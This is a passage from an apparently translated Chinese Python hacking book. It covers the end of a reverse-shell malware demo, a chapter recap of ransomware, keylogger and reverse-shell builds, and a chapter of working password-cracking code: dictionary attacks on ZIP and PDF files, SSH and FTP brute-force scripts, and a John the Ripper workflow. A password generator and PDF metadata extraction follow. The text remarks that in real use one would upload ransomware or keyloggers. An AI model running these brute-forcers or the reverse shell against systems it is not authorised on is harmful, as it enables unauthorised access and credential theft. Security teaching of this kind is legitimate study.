E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $> download test.png
Listening as 0.0.0.0:5002 ...
('127.0.0.1'
```

我们来验证一下：

```
E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $> dir
Volume in drive E is DATA
Volume Serial Number is 644B-A12C

Directory of E:\repos\hacking-tools-book\malwares\advanced-reverse-shell

07/15/2022  09:16 AM    <DIR>          .
07/15/2022  09:16 AM    <DIR>          ..
07/14/2022  11:20 AM            15,364 client.py
07/14/2022  08:58 AM               190 notes.txt
07/14/2022  08:58 AM                55 requirements.txt
07/15/2022  08:48 AM            12,977 server.py
07/15/2022  09:11 AM           289,845 test.png
07/15/2022  09:16 AM         1,280,058 test.wav
               6 File(s)      1,598,489 bytes
               2 Dir(s)  514,511,704,064 bytes free
E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $>
```

下载它：

```
E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $> download test.wav
Listening as 0.0.0.0:5002 ...
('192.168.1.100', 50375) connected.
Receiving test.wav: 100%|
The file test.wav is sent.
E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $> local ls -lt
total 1552
-rw-r--r-- 1 root root 1280058 Jul 15 08:19 test.wav
-rw-r--r-- 1 root root  289845 Jul 15 08:13 test.png
-rw-r--r-- 1 root root   12689 Jul 15 07:48 server.py
E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $>
```

太棒了，我们还可以将当前目录切换到我们想要的任何路径，比如系统文件所在的路径：

```
E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $> cd C:\Windows\System32
C:\Windows\System32 $> dir
Volume in drive C is OS
Volume Serial Number is 5CE3-F4B0

Directory of C:\Windows\System32

07/01/2022  02:53 PM    <DIR>          .
07/01/2022  02:53 PM    <DIR>          ..
```

我也执行了 `dir` 命令来查看系统文件。当然，除了使用 `dir` 列出文件外，请不要尝试在这里做任何其他操作。本演示的目标是展示程序的主要功能。如果你运行 `exit` 返回到解释器并执行 `list`，你会看到那里也反映了 CWD（当前工作目录）的更改。让我们回到之前的目录，并尝试将一个随机文件上传到客户端机器：

```
E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $> local dd if=/dev/urandom of=random_dd.txt bs=10M count=1
1+0 records in
1+0 records out
10485760 bytes (10 MB, 10 MiB) copied, 0.0754553 s, 139 MB/s
E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $> local ls -lt
total 11792
-rw-r--r-- 1 root root 10485760 Jul 15 08:28 random_dd.txt
-rw-r--r-- 1 root root  1280058 Jul 15 08:19 test.wav
-rw-r--r-- 1 root root   289845 Jul 15 08:13 test.png
-rw-r--r-- 1 root root    12609 Jul 15 07:48 server.py
E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $> upload random_dd.txt
Listening as 0.0.0.0:5002 ...
('192.168.1.100', 50448) connected.
Sending random_dd.txt: 100%|████████████████████████████████████████| 10.0M/10.0M [00:17<00]
The file random_dd.txt is received.
```

我在我的服务器机器上使用 `dd` 命令生成了一个随机的 10MB 文件，用于测试上传命令。让我们验证一下它是否在那里：

```
E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $> dir
Volume in drive E is DATA
Volume Serial Number is 644B-A12C

Directory of E:\repos\hacking-tools-book\malwares\advanced-reverse-shell

07/15/2022  09:28 AM    <DIR>          .
07/15/2022  09:28 AM    <DIR>          ..
07/14/2022  11:20 AM            15,364 client.py
07/14/2022  08:58 AM               190 notes.txt
07/15/2022  09:29 AM        10,485,760 random_dd.txt
07/14/2022  08:58 AM                55 requirements.txt
07/15/2022  08:48 AM            12,977 server.py
07/15/2022  09:11 AM           289,845 test.png
07/15/2022  09:16 AM         1,280,058 test.wav
              7 File(s)     12,084,249 bytes
              2 Dir(s)  514,501,218,304 bytes free

E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $>
```

**最后，在 Windows 资源管理器中验证所有上传的文件：**

| 名称 | 修改日期 | 类型 | 大小 |
|---|---|---|---|
| client | 2022/7/14 11:20 | Python 源文件 | 16 KB |
| notes | 2022/7/14 8:58 | 文本文档 | 1 KB |
| random_dd | 2022/7/15 9:29 | 文本文档 | 10,240 KB |
| requirements | 2022/7/14 8:58 | 文本文档 | 1 KB |
| server | 2022/7/15 8:48 | Python 源文件 | 13 KB |
| test | 2022/7/15 9:11 | PNG 文件 | 284 KB |
| test | 2022/7/15 9:16 | WAV 文件 | 1,251 KB |

在现实世界中，你可能想要上传恶意程序，如勒索软件、键盘记录器或任何其他恶意软件。现在，你已经对这些程序的工作原理有了信心，并准备好识别那些可能窃取你的个人或凭证信息的程序了。

这个反向shell有很多很酷的功能。然而，它并不完美。一个主要缺点是所有操作都是明文的。如果你发送一张图片，它是明文可见的，这意味着任何人都可以使用中间人攻击嗅探到这些数据。你的主要挑战之一是为这个程序的每个方面添加加密，例如使用基于 SSH 的安全复制协议传输文件。

这个反向shell程序并不总是用于恶意目的。我个人使用它来同时控制同一地点的多台机器，并在它们之间快速传输文件。

好了！关于这个恶意软件的介绍就到这里。下一章再见！

### 章节总结

太棒了！在这一章中，我们运用 Python 技能构建了三个高级恶意软件。我们首先创建了一个使用密码加密和解密任何类型文件或文件夹的勒索软件。接着，我们制作了一个监听按键并通过电子邮件或报告发送到文件的键盘记录器。然后，我们构建了一个可以执行并将 shell 命令结果发送到远程服务器的反向 shell。最后，我们为反向 shell 添加了许多功能，包括截屏、录制麦克风、下载和上传文件等等。

## 第三章：构建密码破解器

密码破解器是一种用于恢复或“破解”丢失或遗忘密码的工具或软件程序。网络安全专业人员经常使用这些工具来测试密码强度，或恢复丢失或遗忘的密码以访问系统或账户。然而，恶意行为者也可能利用它们尝试未经授权访问系统或账户。执行密码破解有几种不同的方式，包括：

- **暴力破解**：尝试所有可能的字符组合来破解密码。
- **字典攻击**：使用字典来破解密码。将最常用的密码作为字典，并尝试破解密码。
- **混合攻击**：结合前两种攻击方式。

在本章中，我们将构建密码破解工具，允许用户指定词表，即要使用的密码列表。在这种情况下，我们将让用户决定使用哪种破解技术。

我们将在以下领域构建密码破解器：

- **破解 ZIP 文件**：如你所知，ZIP 文件是一种用于存储压缩文件的文件格式；这些文件可以使用密码进行压缩和解压缩。
- **破解 PDF 文档**：PDF 文件是一种用于存储文档的文件格式；这些文件可以使用密码进行保护。
- **暴力破解 SSH 服务器**：SSH 是一种安全的 Shell 协议，通常通过密码连接到远程服务器。我们将构建一个 Python 工具，从词表中读取并尝试猜测密码。
- **破解 FTP 服务器**：FTP 是一种文件传输协议，通常通过密码在远程服务器之间传输文件。类似地，我们将构建一个 Python 工具，从词表中读取并尝试预测密码。

### 破解 ZIP 文件

假设你负责调查一台嫌疑人的计算机，并发现了一个似乎非常重要但受密码保护的 ZIP 文件。在本节中，你将学习编写一个简单的 Python 脚本，使用字典攻击尝试破解 ZIP 文件的密码。

请注意，Linux 中有更方便的工具来破解 ZIP 文件，例如 John the Ripper 或 fcrackzip（本在线教程向你展示如何使用它们）。这段代码的目标是用 Python 编程语言实现相同的功能，因为这是一本 Python 实践书籍。

我们将使用 Python 内置的 zipfile 模块和第三方 tqdm 库来打印进度条：

```
$ pip install tqdm
```

如前所述，我们将使用字典攻击，这意味着我们需要一个词表来破解这个受密码保护的 ZIP 文件。我们将使用大型 RockYou 词表（大小约为 133MB）。如果你使用的是 Kali Linux，可以在 /usr/share/wordlists/rockyou.txt.gz 路径下找到它。否则，你可以在此处下载。

你也可以使用 crunch 工具根据你的指定生成自定义词表。

打开一个名为 zip_cracker.py 的新 Python 文件，并跟随操作：

```
from tqdm import tqdm
import zipfile, sys
```

让我们从命令行参数中读取目标 ZIP 文件和词表路径：

```
# 你想要破解密码的 ZIP 文件
zip_file = sys.argv[1]
# 你想要使用的密码列表路径
wordlist = sys.argv[2]
```

要在 Python 中读取 ZIP 文件，我们使用 zipfile.ZipFile() 类，它具有打开、读取、写入、关闭、列出和提取 ZIP 文件的方法（这里我们只使用 extractall() 方法）：

```
# 初始化 Zip File 对象
zip_file = zipfile.ZipFile(zip_file)
# 计算此词表中的单词数量
n_words = len(list(open(wordlist, "rb")))
# 打印密码总数
print("Total passwords to test:", n_words)
```

注意，我们读取整个词表，然后只获取要测试的密码数量；这在 tqdm 中会很有帮助，这样我们就可以跟踪破解过程的进度。以下是代码的其余部分：

```
with open(wordlist, "rb") as wordlist:
    for word in tqdm(wordlist, total=n_words, unit="word"):
        try:
            zip_file.extractall(pwd=word.strip())
        except:
            continue
        else:
            print("[+] Password found:", word.decode().strip())
            exit(0)
print("[!] Password not found, try other wordlist.")
```

由于 wordlist 现在是一个 Python 生成器，使用 tqdm 不会提供太多进度信息；我引入了 total 参数，以便向 tqdm 提供文件中单词数量的信息。

我们打开词表，逐个单词读取，并尝试将其作为密码来提取 ZIP 文件。读取整行会包含换行符。因此，我们使用 strip() 方法去除空白字符。当密码不正确时，extractall() 方法会引发异常，这样我们就可以继续尝试下一个密码。否则，我们将打印正确的密码并退出程序。

查看我的结果：

```
root@rockikz:~$ gunzip /usr/share/wordlists/rockyou.txt.gz
root@rockikz:~$ python3 zip_cracker.py secret.zip
/usr/share/wordlists/rockyou.txt
Total passwords to test: 14344395
3%|█ | 435977/14344395 [01:15<40:55, 5665.23word/s]
[+] Password found: abcdef12345
```

有超过 1400 万个真实密码需要测试，在我的 CPU 上每秒可以进行超过 5600 次测试。你可以在任何你想要的 ZIP 文件上尝试。确保密码包含在列表中以测试代码。如果你愿意，可以获得与我使用的相同的 ZIP 文件。我在 Linux 上使用 gunzip 命令解压了在 Kali Linux 上找到的 RockYou ZIP 文件。

如你所见，在我的情况下，我在大约 43.5 万次尝试后找到了密码，在我的机器上大约花了一分钟。请注意，RockYou 词表有超过 1400 万个单词，这些是最常用的密码，按频率排序。

如你所知，Python 默认在单个 CPU 核心上运行。你可以使用内置的 multiprocessing 模块在机器的多个 CPU 核心上运行代码。例如，如果你有八个核心，你可能会获得高达 8 倍的速度提升。

### 破解 PDF 文件

假设你获得了一个受密码保护的 PDF 文件，并且访问它是你的首要任务，但不幸的是，你忘记了密码。因此，在这个阶段，你将寻找能立即给你结果的最佳方法。在本节中，你将学习如何使用两种方法破解 PDF 文件：使用 Python 暴力破解 PDF 文件。提取 PDF 密码哈希并使用 John the Ripper 工具破解它。在我们开始之前，让我们安装所需的库：

```
$ pip install pikepdf tqdm
```

#### 使用 Pikepdf 暴力破解 PDF

pikepdf 是一个 Python 库，允许我们创建、操作和修复 PDF 文件。它提供了对 C++ QPDF 库的 Pythonic 封装。我们不会使用 pikepdf 来做这个；我们只需要打开受密码保护的 PDF 文件。如果成功，意味着密码正确，否则将引发 PasswordError 异常：

```
import pikepdf, sys
from tqdm import tqdm
# 目标 PDF 文件
pdf_file = sys.argv[1]
# 词表文件
wordlist = sys.argv[2]
# 加载密码列表
passwords = [line.strip() for line in open(wordlist)]
# 遍历密码
for password in tqdm(passwords, "Decrypting PDF"):
    try:
        # 打开 PDF 文件
        with pikepdf.open(pdf_file, password=password) as pdf:
            # 密码解密成功，跳出循环
            print("[+] Password found:", password)
            break
    except pikepdf._qpdf.PasswordError as e:
        # 密码错误，继续循环
        continue
```

首先，我们加载从命令行传递的词表文件。你也可以使用 RockYou 列表（如 ZIP 破解器代码中所示）或其他大型词表。

接下来，我们遍历列表，并通过将密码参数传递给 pikepdf.open() 方法，尝试使用每个密码打开文件，如果密码不正确，这将引发 pikepdf._qpdf.PasswordError。如果是这种情况，我们将继续测试下一个密码。我们在这里使用 tqdm 只是为了打印剩余单词数量的进度。查看我的结果：
$ python pdf_cracker.py foo-protected.pdf

#### 使用 John the Ripper 破解 PDF

John the Ripper 是一款免费、快速的密码破解软件工具，可在多种平台上使用。不过，我们这里将使用 Kali Linux 操作系统，因为它已经预装了该工具。首先，我们需要一种方法从要破解的 PDF 文件中提取密码哈希，以便其格式适合在 John 工具中进行破解。幸运的是，有一个 Python 脚本 [pdf2john.py](pdf2john.py) 可以完成这项工作。

```
root@rockikz:~/pdf-cracking# wget https://raw.githubusercontent.com/truongkma/ctf-tools/master/John/run/pdf2john.py
--2020-05-18 00:39:27--  https://raw.githubusercontent.com/truongkma/ctf-tools/master/John/run/pdf2john.py
Resolving raw.githubusercontent.com (raw.githubusercontent.com)... 151.101.0.133, 151.101.64.133, 151.101.128.133, ...
Connecting to raw.githubusercontent.com (raw.githubusercontent.com)|151.101.0.133|:443... connected.
HTTP request sent, awaiting response... 200 OK
Length: 13574 (13K) [text/plain]
Saving to: ‘pdf2john.py’

pdf2john.py        100%[===================>]  13.26K  --.-KB/s    in 0.09s   

2020-05-18 00:39:28 (148 KB/s) - ‘pdf2john.py’ saved [13574/13574]

root@rockikz:~/pdf-cracking# ls
foo-protected.pdf  pdf2john.py
root@rockikz:~/pdf-cracking#
```

将你的受密码保护的 PDF 文件放入当前目录（我的文件名为 foo-protected.pdf），然后运行以下命令：
`root@rockikz:~/pdf-cracking# python3 pdf2john.py foo-protected.pdf | sed "s/::.*$//" | sed "s/^.*://" | sed -r 's/^{2}//' | sed 's/.\{1\}$//' > hash`
这将提取 PDF 的密码哈希到一个名为 `hash` 的新文件中。以下是我的执行结果：

```
root@rockikz:~/pdf-cracking# python3 pdf2john.py foo-protected.pdf | sed "s/::.*$//" | sed "s/^.*://" | sed -r 's/^{2}//' | sed 's/.\{1\}$//' > hash
root@rockikz:~/pdf-cracking# cat hash
$pdf$4*4*128*-4*1*16*5cb61dc85566dac748c461e77d0e8ada*32*42341f937d1dc86a7dbdaae1fa14f1b326bf4e5e4a758a4164004e56fffa0108*32*d81a2f1a95040566a63bdf52be82e144b7d589155f4956a125e3bcac0d151647
```

将密码哈希保存到 `hash` 文件后，我使用了 `cat` 命令将其打印到屏幕上。
最后，我们使用这个哈希文件来破解密码：

```
root@rockikz:~/pdf-cracking# john hash
Using default input encoding: UTF-8
Loaded 1 password hash (PDF [MD5 SHA2 RC4/AES 32/64])
Cost 1 (revision) is 4 for all loaded hashes
Will run 4 OpenMP threads
Proceeding with single, rules:Single
Press 'q' or Ctrl-C to abort, almost any other key for status
Almost done: Processing the remaining buffered candidate passwords, if any.
Proceeding with wordlist:/usr/share/john/password.lst, rules:wordlist
012345         (?)     
g 0?00 0:00:00 DONE 2/3 (2020-05-18 00:51) 1.851g/s 4503p/s 4503c/s 4503C/s chacha..8987654321
Use the "--show --format=PDF" options to display all of the cracked passwords reliably
Session completed
root@rockikz:~/pdf-cracking#
```

我们只需使用命令 `john [哈希文件]`。如你所见，密码是 `012345`，破解速度为 4503p/s。
有关在 Linux 上破解 PDF 文档的更多信息，请查看[这份在线指南](https://www.google.com)。
就是这样，我们的任务完成了，我们已经成功学会了使用两种方法破解 PDF 密码：pikepdf 和 John the Ripper。

我们在 2137 次尝试后找到了密码，耗时约 6 秒。如你所见，速度接近 320 个词/秒。我们将在下一小节中了解如何提高这个速率。

### 暴力破解 SSH 服务器

同样，Linux 下有很多开源工具可以用于暴力破解 SSH，例如 Hydra、Nmap 和 Metasploit。但是，本节将教你如何从头开始使用 Python 制作一个 SSH 暴力破解脚本。

在本节中，我们将使用 [paramiko 库](https://github.com/paramiko/paramiko)，它为我们提供了一个便捷的 SSH 客户端接口。安装它：

```
$ pip install paramiko colorama
```

我们再次使用 `colorama` 来彩色打印输出。新建一个 Python 文件，并导入所需的模块：

```
import paramiko, socket, time
from colorama import init, Fore
# initialize colorama
init()
GREEN = Fore.GREEN
RED = Fore.RED
RESET = Fore.RESET
BLUE = Fore.BLUE
```

现在，让我们构建一个函数，它接收主机名、用户名和密码，并告诉我们该组合是否正确：

```
def is_ssh_open(hostname, username, password):
    # initialize SSH client
    client = paramiko.SSHClient()

    # add to know hosts
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    try:
        client.connect(hostname=hostname, username=username, password=password, timeout=3)
    except socket.timeout:
        # this is when host is unreachable
        print(f"{RED}[!] Host: {hostname} is unreachable, timed out.{RESET}")
        return False
    except paramiko.AuthenticationException:
        print(f"[!] Invalid credentials for {username}: {password}")
        return False
    except paramiko.SSHException:
        print(f"{BLUE}[*] Quota exceeded, retrying with delay...{RESET}")
        # sleep for a minute
        time.sleep(60)
        return is_ssh_open(hostname, username, password)
    else:
        # connection was established successfully
        print(f"{GREEN}[+] Found combo:\n\t HOSTNAME: {hostname}\n\t USERNAME: {username}\n\t PASSWORD: {password}{RESET}")
        return True
```

这里有很多内容。首先，我们使用 `paramiko.SSHClient()` 类初始化 SSH 客户端，它是与 SSH 服务器会话的高级表示。

其次，我们设置了连接到未知主机密钥的服务器时的策略。我们使用了 `paramiko.AutoAddPolicy()`，这是一种自动将主机名和新的主机密钥添加到本地主机密钥并保存的策略。

最后，我们尝试使用 `client.connect()` 方法连接到 SSH 服务器并进行身份验证，超时时间设置为 3 秒。该方法可能引发以下异常：

-   `socket.timeout`：在 3 秒内无法到达主机时。
-   `paramiko.AuthenticationException`：当用户名和密码组合不正确时。
-   `paramiko.SSHException`：当短时间内进行了大量登录尝试时（换句话说，服务器检测到这是某种形式的密码猜测攻击），我们将知晓此情况，休眠一分钟后递归地再次调用该函数，参数不变。

如果上述异常均未引发，则连接成功建立，且凭据正确，在这种情况下我们返回 `True`。

由于这是一个命令行脚本，我们将解析通过命令行传递的参数：

```
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="SSH Bruteforce Python script.")
    parser.add_argument("host", help="Hostname or IP Address of SSH Server to bruteforce.")
    parser.add_argument("-P", "--passlist", help="File that contain password list in each line.")
    parser.add_argument("-u", "--user", help="Host username.")

    # parse passed arguments
    args = parser.parse_args()

    host = args.host
    passlist = args.passlist
    user = args.user

    # read the file
    passlist = open(passlist).read().splitlines()

    # brute-force
    for password in passlist:
        if is_ssh_open(host, user, password):
            # if combo is valid, save it to a file
            open("credentials.txt", "w").write(f"{user}@{host}:{password}")
            break
```

我们解析参数以获取主机名、用户名和密码列表文件，然后遍历字典文件中的所有密码。我在本地 SSH 服务器上运行了此脚本：

```
$ python bruteforce_ssh.py 192.168.1.101 -u test -P wordlist.txt
```

这是一张截图：

![](img/34289ac1ca48c20ab28889d99565e5a4_209_0.png)

`wordlist.txt` 是一个 Nmap 密码列表文件，包含超过 5000 个密码。我是从 Kali Linux 操作系统路径 `/usr/share/wordlists/nmap.lst` 获取的。你也可以使用我们在前面章节中看到的其他字典文件，比如 RockYou。如果你想生成自定义字典文件，我建议你[使用 Crunch 工具](https://example.com)。

如果你已经有 SSH 服务器在运行，我建议你创建一个新用户进行测试（就像我做的那样），并将一个密码放入你将在此脚本中使用的列表中。

你会注意到，它比离线破解（如 ZIP 或 PDF）要慢。针对在线服务器（如 SSH 或 FTP）进行暴力破解是相当具有挑战性的，如果你尝试次数过多，服务器通常会封锁你的 IP。

### 暴力破解 FTP 服务器

我们将使用 Python 内置的 [ftplib 模块](https://docs.python.org/3/library/ftplib.html)，并安装 colorama：

```
$ pip install colorama
```

现在，为了演示，我已在本地网络中的一台 Linux 机器上搭建了一个 FTP 服务器。更具体地说，我安装了 vsftpd 程序（一个非常安全的 FTP 守护进程），这是一个用于类 Unix 系统的 FTP 服务器。如果你想这样做，以下是我用来设置并运行它的命令：

```
root@rockikz:~$ sudo apt-get update
root@rockikz:~$ sudo apt-get install vsftpd
root@rockikz:~$ sudo service vsftpd start
```

然后确保你有一个用户，并且在 `/etc/vsftpd.conf` 文件中设置了 `local_enable=YES` 配置。现在开始编码，打开一个新的 Python 文件，命名为 bruteforce_ftp.py：

```
import ftplib, argparse
from colorama import Fore, init # 用于彩色输出，无其他作用

# 初始化控制台颜色支持（适用于 Windows）
init()

# FTP 端口，即 21
port = 21
```

我们已经导入了库并设置了 FTP 端口，即 21。现在，让我们编写核心函数，该函数接受主机、用户名和密码作为参数，并返回凭证是否正确：

```
def is_correct(host, user, password):
    # 初始化 FTP 服务器对象
    server = ftplib.FTP()
    print(f"[!]", password)
    try:
        # 尝试连接到 FTP 服务器，超时时间为 5 秒
        server.connect(host, port, timeout=5)
        # 使用凭证（用户名和密码）登录
        server.login(user, password)
    except ftplib.error_perm:
        # 登录失败，凭证错误
        return False
    else:
        # 凭证正确
        print(f" {Fore.GREEN} [+] 找到凭证: ")
        print(f" \t 主机: {host} ")
        print(f" \t 用户: {user} ")
        print(f" \t 密码: {password}{Fore.RESET} ")
        return True
```

我们使用 ftplib.FTP() 初始化 FTP 服务器对象，然后连接到该主机并尝试登录。当凭证不正确时，这会引发异常，因此如果引发异常，我们将返回 False，否则返回 True。我将使用一个已知密码列表。你可以随意使用我们在前面部分中使用的任何文件。我使用的是之前在暴力破解 SSH 代码中使用的 Nmap 密码列表。它位于 `/usr/share/wordlists/nmap.lst` 路径下。你可以从[这里](here)获取它。

你可以将你 FTP 服务器的实际密码添加到列表中以测试程序。
现在，让我们使用 argparse 模块来解析命令行参数：

```
if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="FTP 服务器暴力破解脚本")
    parser.add_argument("host", help="要暴力破解的 FTP 服务器的主机名或 IP 地址。")
    parser.add_argument("-u", "--user", help="主机用户名")
    parser.add_argument("-P", "--passlist", help="包含以换行符分隔的密码列表的文件")
    args = parser.parse_args()

    # FTP 服务器的主机名或 IP 地址
    host = args.host

    # FTP 服务器的用户名，Linux 默认为 root
    user = args.user

    # 读取密码字典
    passwords = open(args.passlist).read().split("\n")
    print("[+] 要尝试的密码数量:", len(passwords))

    # 逐一遍历密码
    # 如果找到密码，则跳出循环
    for password in passwords:
        if is_correct(host, user, password):
            break
```

很好！这是我的运行结果：

```
$ python bruteforce_ftp.py 192.168.1.113 -u test -P wordlist.txt
```

输出：

```
[!] 正在尝试 12345678
[!] 正在尝试 1234567
[!] 正在尝试 abc123
[!] 正在尝试 nicole
[!] 正在尝试 daniel
[!] 正在尝试 monkey
[+] 找到凭证:
    主机: 192.168.1.113
    用户: test
    密码: abc123
```

### 制作密码生成器

正如你可能猜到的，系统使用弱密码非常危险，因为你的密码可能会作为数据泄露的一部分出现在互联网上。这就是为什么拥有强密码至关重要。

在本节中，你将学习如何借助 Python 中的 secrets 和 random 模块生成强密码。密码生成器允许用户根据偏好创建随机且定制化的强密码。

我们将使用 argparse 模块来简化解析用户提供的命令行参数。

让我们开始吧：

```
import argparse, secrets, random, string
```

我们不需要安装任何东西，因为我们使用的所有库都是 Python 内置的。

我们使用 argparse 模块来解析命令行参数，string 用于获取字符串类型（如大写、小写、数字和标点符号），random 和 secrets 模块用于生成随机数据。

#### 解析命令行参数

让我们初始化参数解析器：

```
# 设置参数解析器
parser = argparse.ArgumentParser(
    prog='密码生成器',
    description='使用此工具生成任意数量的密码。'
)
```

接下来，我们继续向解析器添加参数。前四个参数将是每种字符类型的数量：数字、小写字母、大写字母和特殊字符；我们还将这些参数的类型设置为整数：

```
# 将参数添加到解析器
parser.add_argument("-n", "--numbers", default=0, help="密码中数字的数量", type=int)
parser.add_argument("-l", "--lowercase", default=0, help="密码中小写字母的数量", type=int)
parser.add_argument("-u", "--uppercase", default=0, help="密码中大写字母的数量", type=int)
parser.add_argument("-s", "--special-chars", default=0, help="密码中特殊字符的数量", type=int)
```

接下来，如果用户希望传递密码的总字符数，而不是指定每种字符类型的精确数量，那么 -t 或 --total-length 参数可以处理这个需求：

```
# 添加总密码长度参数
parser.add_argument("-t", "--total-length", type=int,
    help="密码的总长度。如果提供了此参数，将忽略 -n, -l, -u 和 -s，并根据指定长度生成完全随机的密码")
```

以下两个参数是存储密码的输出文件以及要生成的密码数量。数量是一个整数，输出文件是一个字符串（默认值）：

```
# 数量是数字，所以我们检查其类型为 int。
parser.add_argument("-a", "--amount", default=1, type=int)
parser.add_argument("-o", "--output-file")
```

最后但同样重要的是，我们使用 ArgumentParser 类的 parse_args() 方法解析命令行以获取这些参数。如果我们不调用此方法，解析器将不会检查任何内容，也不会引发任何异常：

```
# 解析命令行参数。
args = parser.parse_args()
```

#### 开始生成

我们继续程序的主要部分：密码循环。在这里，我们生成用户指定数量的密码。我们需要定义一个密码列表来保存所有生成的密码：

```
# 密码列表
passwords = []

# 循环遍历要生成的密码数量。
for _ in range(args.amount):
```

在 for 循环中，我们首先检查是否提供了 total_length。如果是，我们直接使用指定的长度生成随机密码：

```
    if args.total_length:
        # 根据 total_length 指定的长度，
        # 使用所有可用字符生成随机密码
        passwords.append(''.join([secrets.choice(string.digits +
        string.ascii_letters + string.punctuation) \
        for _ in range(args.total_length)]))
```

我们使用 secrets 模块而不是 random 模块来生成密码学强度的随机密码，更多详情请参阅[此在线教程](this online tutorial)。

否则，我们创建一个密码列表，该列表首先包含所有可能的字母，然后是密码字符串：

```
    else:
        password = []
```

我们将可能的字母、数字和特殊字符添加到密码列表中。对于每种类型，我们检查是否已传递给解析器。我们从 string 模块获取相应的字母：

```
        # 密码应包含多少个数字
        for _ in range(args.numbers):
            password.append(secrets.choice(string.digits))

        # 密码应包含多少个大写字母
```## 保存密码

在密码循环之后，我们检查用户是否指定了输出文件。如果是这样，我们只需打开文件（如果文件不存在则会创建）并写入密码列表：

```
# 将密码存储到 .txt 文件。
if args.output_file:
    with open(args.output_file, 'w') as f:
        f.write('\n'.join(passwords))
```

在所有情况下，我们都打印出密码：
```
print('\n'.join(passwords))
```

### 运行代码

现在让我们使用这个脚本来生成不同的密码组合。首先，打印帮助信息：

```
$ python password_generator.py --help
usage: Password Generator. [-h] [-n NUMBERS] [-l LOWERCASE]
[-u UPPERCASE] [-s SPECIAL_CHARS] [-t TOTAL_LENGTH]
[-a AMOUNT] [-o OUTPUT_FILE]
Generate any number of passwords with this tool.
```

```
optional arguments:
-h, --help            show this help message and exit
-n NUMBERS, --numbers NUMBERS
                      Number of digits in the PW
-l LOWERCASE, --lowercase LOWERCASE
                      Number of lowercase chars in the PW
-u UPPERCASE, --uppercase UPPERCASE
                      Number of uppercase chars in the PW
-s SPECIAL_CHARS, --special-chars SPECIAL_CHARS
                      Number of special chars in the PW
-t TOTAL_LENGTH, --total-length TOTAL_LENGTH
                      The total password length. If passed,
                      it will ignore -n, -l, -u and -s, and generate completely
                      random passwords with the specified length
-a AMOUNT, --amount AMOUNT
-o OUTPUT_FILE, --output-file OUTPUT_FILE
```

内容很多，我们从 `--total-length` 或 `-t` 参数开始：

```
$ python password_generator.py --total-length 12
uQPXL'bkBV>#
```

这生成了一个长度为12的密码，包含了所有可能的字符。好的，让我们生成5个这样的不同密码：

```
$ python password_generator.py --total-length 12 --amount 10
&8I-%5r>2&W&
k&DW
=/se-I?M&,Q!
YZF:Ltv*:?m#.
VTJO%dKrb9w6
```

太棒了！让我们生成一个包含五个小写字母、两个大写字母、三个数字和一个特殊字符的密码，总共11个字符：

```
$ python password_generator.py -l 5 -u 2 -n 3 -s 1
1^n3GqxoIS3
```

好的，基于相同的规则生成五个不同的密码：

```
$ python password_generator.py -l 5 -u 2 -n 3 -s 1 -a 5
Xs7iM%x2ia2
ap6xTCon3.c
|Rx2dDf78xx
c11=jozGsO5
Uxi^fG914gi
```

太好了！我们还可以生成6位的随机PIN码：

```
$ python password_generator.py -n 6 -a 5
743582
810063
627433
801039
118201
```

添加四个大写字母并保存到名为 keys.txt 的文件：

```
$ python password_generator.py -n 6 -u 4 -a 5 --output-file keys.txt
75A7K66G2H
H33DPK1658
7443ROVD92
8U2HS2R922
ToQ2ET2842
```

一个新的 keys.txt 文件将出现在当前工作目录中，包含这些密码。你可以生成任意数量的密码，比如5000个：

```
$ python password_generator.py -n 6 -u 4 -a 5000 --output-file keys.txt
```

优秀！你已经成功使用Python代码创建了一个密码生成器！看看你如何为这个程序添加更多功能。

对于长列表，你可能不想将结果打印到控制台，因此可以省略代码中最后一行将生成的密码打印到控制台的部分。

### 章节总结

恭喜！你现在知道如何在Python中构建密码破解器及其基本功能。在本章中，我们从破解ZIP和PDF文件的密码开始。之后，我们构建了用于在线破解SSH和FTP服务器的脚本。

在下一章，我们将使用Python进行取证调查。

## 第4章：取证调查

取证调查是收集关于犯罪或事故证据的实践。在本章中，我们将使用Python进行数字取证分析。首先，我们从PDF文档、图像、视频和音频文件中提取元数据。接下来，我们利用Python从Chrome浏览器中提取密码和Cookie。之后，我们将构建一个在图像中隐藏数据的Python程序。然后考虑更改我们的MAC地址以防止路由器阻止你的计算机。最后，我们看看如何在Windows和基于Unix的机器上使用Python提取保存的Wi-Fi密码。

### 从文件中提取元数据

在这段代码中，我们将构建一个程序，根据用户提供的文件扩展名，打印PDF文档、视频、音频和图像文件的元数据。

#### 提取PDF元数据

PDF中的元数据是关于PDF文档的有价值信息。它包括文档的标题、作者、最后修改日期、创建日期、主题等等。一些PDF文件包含的信息比其他文件多，在本节中，你将学习如何在Python中提取PDF元数据。

Python中有很多库和工具可以完成同样的事情，但我喜欢使用`pikepdf`，因为它是一个活跃且维护良好的库。让我们安装它：

```
$ pip install pikepdf
```

正如上一章提到的，`pikepdf`是C++ QPDF库的一个Python风格封装。让我们在脚本中导入它：

```
import sys, pikepdf
```

我们还将使用`sys`模块从命令行参数获取文件名。

现在让我们创建一个函数，接受PDF文档文件名作为参数，并将PDF元数据作为Python字典返回：

```
def get_pdf_metadata(pdf_file):
```

```
# 读取pdf文件
```

```
    pdf = pikepdf.Pdf.open(pdf_file)

    # .docinfo属性包含PDF文档的所有元数据

    return dict(pdf.docinfo)
```

输出：
```
/Author :
/CreationDate : D:20190528000751Z
/Creator : LaTeX with hyperref package

/Keywords :
/ModDate : D:20190528000751Z
/PTEX.Fullbanner : This is pdfTeX, Version 3.14159265-2.6-1.40.17
(TeX Live 2016) kpathsea version 6.2.2
/Producer : pdfTeX-1.40.17
/Subject :
/Title :
/Trapped : /False
```

我们知道最后修改日期和创建日期；我们还看到用于生成此文档的程序，即pdfTeX。
